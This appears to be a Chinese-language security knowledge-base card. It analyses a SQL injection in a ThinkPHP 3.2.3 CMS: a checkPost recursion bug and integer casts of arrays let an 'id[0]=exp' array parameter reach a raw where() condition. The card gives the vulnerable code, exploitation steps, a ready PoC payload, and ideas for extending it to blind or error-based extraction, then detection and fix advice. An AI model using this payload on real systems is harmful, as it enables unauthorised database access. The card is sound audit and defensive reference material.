---
id: web-generic-sqli-thinkphp32-cms-checkpost-array-recursion-bypass-int-cast-exp-where-injection
title: ThinkPHP 3.2.3 某 CMS 参数检查 checkPost 递归丢键：id 传数组绕过 is_numeric 校验，经 (int)数组=1 / intval(数组)=1 跳过状态判断，where('id' => $orderId) 的 exp 数组条件注入
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp32-checkpost-array-recursion-int-cast-exp-where-injection
tags:
- php
- thinkphp
- thinkphp32
- sqli
- where-array
- exp-operator
- integer-cast
- input-validation-bypass
- cms
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1474
  verified_at: '2026-12-21T14:39:16+08:00'
  notes: 已对照原文与6图核对：balanceNofty 调用 Tool::checkPost($_GET, is_numeric 规则, true, $validate) 后取 $_GET[id] 进 orderNotice；checkPost 数组递归 self::checkPost($value,...) 丢原始键导致 is_numeric 白名单失效；paySuccessEditStatus 的 (int)$orderId===0 与 saveStatus 的 intval($orderId)===false 对非空数组均得 1 通过；最终 M(order)->where(id=>$orderId) 走 TP3 exp 数组条件；数据库日志截图 WHERE id =1=1 or 1#orich1 test 一致。已修正卡内 payload 与 staging 草稿中 orichi1 拼写为原文的 orich1。原文未给 CMS 产品名与版本区间，affected_versions 未设。dedup 仅自匹配，TP3 exp 家族候选入口/前置校验不同非同链。未验证点：PoC 未执行。
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp32-cms-checkpost-array-recursion-bypass-int-cast-exp-where-injection/
draft: false
kb_aliases:
- checkPost 数组绕过
- checkPost 递归丢键
- is_numeric 数组绕过
- ThinkPHP exp 数组注入
- id[0]=exp&id[1]=payload
- intval 非空数组 = 1
- orderNotice 注入
- 某 CMS balanceNofty 注入
---

## 一句话结论

某 ThinkPHP 3.2.3 开发的 CMS 在 `balanceNofty()` 里用自研 `Tool::checkPost()` 强制 `id`/`address_id` 必须是数字（`is_numeric` 白名单），但该函数对数组值递归时只把 `$value` 递归传下去、丢失原始字段名 `$key`，于是 `id[0]=exp&id[1]=...` 这样的数组参数在递归里以 `0`/`1` 为键、数值校验全部失效；随后 `orderNotice($orderId)` 链上的 `paySuccessEditStatus()`/`saveStatus()` 对非空数组做 `(int)$orderId` / `intval($orderId)` 都得到 1（分别不等于 0 / false），顺利走过 `where('id' => $orderId)`，被 ThinkPHP 3.2.3 当成 `exp` 表达式的数组值原文拼进 WHERE，构成 SQL 注入。

## 原理

- **入口与调用链**：`balanceNofty()` → `Tool::checkPost($_GET, ['is_numeric' => ['id','address_id']], true, ['id','address_id'])` → `$orderId = $_GET['id']` → `orderNotice($orderId)` → `paySuccessEditStatus($orderId)` → `saveStatus($orderId)` → … → `M('order')->where('id' => $orderId)->getField('user_id')`。
- **checkPost 的设计意图**：`$isCheckNumber === true` 且当前 `$key` 在 `$notCheck['is_numeric']`（`['id','address_id']`）里时要求 `is_numeric($value)`；`$validate` 里的字段必须存在于 `$post`；标量值统一 `$value = addslashes(strip_tags($value))`。
- **缺陷一：数组递归丢键**：`if (is_array($value)) return self::checkPost($value, $notCheck, $isCheckNumber);` 只递归传了 `$value`、检测规则与是否检查数字，**原始字段名 `$key` 丢失**，`$validate` 也回退为 null。递归调用里的 `foreach ($post as $key => &$value)` 中 `$key` 变成攻击者可控的子数组键（`0`、`1`…），`in_array($key, $notCheck['is_numeric'], true)` 对 `0`/`1` 永远不成立，`is_numeric` 校验一次都不会执行；`id` 的值只被逐元素 `addslashes(strip_tags())`（不含引号的 payload 不受影响）。原文示例：`test[1]=have_test`——本意 `test` 的所有值都必须是数字，但递归里 `$key` 已变成 `1` 而不是 `test`。
- **缺陷二：数组强转过数值门槛**：`paySuccessEditStatus()` 开头 `if (($orderId = (int)$orderId) === 0) return false;` —— 非空数组 `(int)` 为 1，`!== 0` 通过；`saveStatus()` 开头 `if (($orderId = intval($orderId)) === false)` —— `intval(数组)` 对非空数组返回 1，`!== false` 通过，随后用 `$orderId=1` 组装 `$param`（`id_d`、`payTime`、`orderStatus=YesPaid`）并 `save($param)` 成功返回，`orderNotice` 里的 `if (empty($status)) return false;` 也被绕过。
- **sink：ThinkPHP 3.2.3 的 where 数组 exp**：`paySuccessEditStatus`/`saveStatus` 里的 `$orderId` 只是函数内局部变量；回到 `orderNotice` 后 `$orderId` 仍是原始数组。`M('order')->where('id' => $orderId)` 在 `$orderId = ['exp', '=1=1 or 1#...']`（由 `id[0]=exp&id[1]=...` 解析而来）时，TP3.2 的 `parseWhereItem` 看到 `$val[0] == 'exp'`，把 `$val[1]` 当原始 SQL 表达式拼进条件，不做转义/绑定：`WHERE id =1=1 or 1#...`。
- **Payload 为什么不需要引号**：`addslashes` 只在递归到标量元素时执行，但只需 `=1=1 or 1#` 这种无引号片段即可改变 WHERE 语义（`#` 注释掉后续），因此 `addslashes`/`strip_tags` 不影响利用。

## 触发条件

- 目标为 ThinkPHP 3.2.3 开发/二次开发的 CMS（原文只称「某 cms」，未给产品名与版本区间）。
- 存在可达的 `balanceNofty()` 接口（或同类 `Tool::checkPost` 校验后把 `$_GET` 数组值直接传入 `where()` 的入口），`$_GET` 可直接传数组参数。
- PHP 数组转整数语义：非空数组 `(int)` / `intval()` 均为 1（空数组为 0），原文环境 2018 年 PHP 5/7 时代均如此。
- 数据库为 MySQL（payload 用 `#` 注释截断）。
- 递归校验只做 `addslashes(strip_tags())`，所以 payload 必须避免引号（本链用 `=1=1 or ...` 即可）。

## 利用步骤

1. 找入口：搜索调用 `Tool::checkPost($_GET, ['is_numeric' => [...]], true, [...])` 后把 `$_GET['id']`（或其它校验字段）原样传入 `orderNotice`/`where` 的方法（原文 `balanceNofty()`）。
2. 确认数组可控：`id[0]=exp&id[1]=...` 会被 PHP 解析成 `['exp', '...']` 数组，且 checkPost 递归后不会因 `is_numeric` 报错。
3. 构造 exp 载荷：`id[0]=exp&id[1]=%3d1=1 or 1%23orich1 test`（`%3d`=`=`，`%23`=`#`），即 `id[1] = '=1=1 or 1#orich1 test'`。
4. 触发 `balanceNofty()` 请求：按原文，`paySuccessEditStatus`/`saveStatus` 因 `(int)`/`intval` 数组得到 1 而放行，最终 `where('id' => $orderId)` 生成 `SELECT user_id FROM db_order WHERE id =1=1 or 1#... LIMIT 1`（原文数据库监控截图记录）。
5. 视回显/日志调整：把 `or` 后的 `1` 改成报错（updatexml/extractvalue）、布尔或 `sleep()` 条件做盲注，或用 `or` 追加子查询，读取其它数据。

## PoC

参数模板（原文）：

```text
id[0]=exp&id[1]=%3d1=1 or 1%23orich1 test
```

URL 编码后等价于：

```text
id[0]=exp&id[1]=%3D1%3D1%20or%201%23orich1%20test
```

原文数据库日志出现（截图）：

```sql
SELECT `user_id` FROM `db_order` WHERE `id` =1=1 or 1#... LIMIT 1
```

关键校验与 sink 代码（原文截图要点）：

```php
// 入口：强制 id/address_id 必须是数字
$validate = ['id', 'address_id'];
Tool::checkPost($_GET, ['is_numeric' => $validate], true, $validate) ? : $this->error('参数错误');
$orderId = $_GET['id'];
$status = $this->orderNotice($orderId);

// 缺陷一：数组递归只传 value，丢掉原始 $key 与 $validate
foreach ($post as $key => &$value) {
    ...
    if (is_array($value)) {
        return self::checkPost($value, $notCheck, $isCheckNumber);   // $key 丢失
    } else {
        if ($isCheckNumber === true && !is_numeric($value)
            && isset($notCheck['is_numeric'])
            && in_array($key, $notCheck['is_numeric'], true)) {       // 递归中 $key=0/1，永不命中
            return false;
        }
        ...
        $value = addslashes(strip_tags($value));
    }
}

// 缺陷二：数组强转成 1 通过前置判断
public function paySuccessEditStatus($orderId) {
    if (($orderId = (int)$orderId) === 0) return false;   // 非空数组 => 1
    ...
    $status = $this->saveStatus($orderId);
    ...
}
public function saveStatus($orderId) {
    if (($orderId = intval($orderId)) === false) {        // 非空数组 => 1
        $this->error = '参数错误'; return false;
    }
    $param = [self::$id_d => $orderId, self::$payTime_d => time(), self::$orderStatus_d => self::$YesPaid];
    return $this->save($param);
}

// sink：$orderId 仍是 ['exp', '=1=1 or 1#...']，TP3.2 把 exp 当原始 SQL 拼进 WHERE
$user_id = M('order')->where('id' => $orderId)->getField('user_id');
```

## 变体与关联

- 同框架同 sink 的已有卡：[[web-generic-sqli-thinkphp3-array-exp-union-blacklist-bypass]]（TP3 `where(array('username'=>$name))` 数组 exp 注入 + WAF 黑名单绕过，入口与前置校验不同）、[[web-generic-sqli-thinkphp-where-exp-array-injection]]（WeiPHP `wp_where()` 把 `['exp', 值]` 转 `Db::raw`，unauth 接口）、[[web-generic-sqli-thinkphp3-parsewhere-special-key-injection]]（where 数组 `_string`/`_complex` 特殊键注入）、[[web-generic-sqli-thinkphp3-order-array-key-value-injection]]（order 数组键值注入）；TP 应用 where 字符串拼接类：[[web-generic-sqli-niushop-getgoodsbylistconditions-attr-array-where-string]]。
- 同模式扩展：任何「只对标量做白名单检查、遇数组就递归且不保留原键」的自定义校验（`foreach + is_array 递归`、`array_walk_recursive`）都可用数组参数绕过；同样，(int)/intval 对非空数组返回 1 的语义可绕过 `(int)$x === 0`、`intval($x) === false` 一类前置判断；最终 sink 可以是 TP3 的 exp/IN 等 where 数组运算符或其它把数组当原始表达式的写法。
- 边界：依赖 TP 3.2.x 的 where 数组 exp 语义（TP5 数组解析不同需另测）；若进入 where 前对 `$orderId` 做 `intval` 赋值或 `is_numeric` 强校验则链断；payload 不能带引号（`addslashes` 会转义）且不能被 `strip_tags` 破坏。

## 检测与防御

- 检测：请求参数出现 `id[0]=exp`/`id[1]=...` 一类数组形态，或数组值以 `=`、`)`、`or ` 开头；访问 `balanceNofty` 等接口携带异常数组参数；DB 日志/SQL 审计出现 `WHERE id =1=1 or 1#` 之类异常条件。
- 防御：修复 `checkPost`——递归时保留原始键/字段规则（把 `$notCheck['is_numeric']` 校验放到 `is_array` 分支之前，或对数组子元素递归时带上原字段名判定）；对 `id` 等字段在入 `where` 前显式 `intval()`/`is_numeric()` 强校验，禁止把 `$_GET` 数组直接传给 `where()`；升级 ThinkPHP 并禁止数组值走 `exp` 原始表达式（参数绑定/字段白名单）；关闭 debug 与 SQL 报错回显。
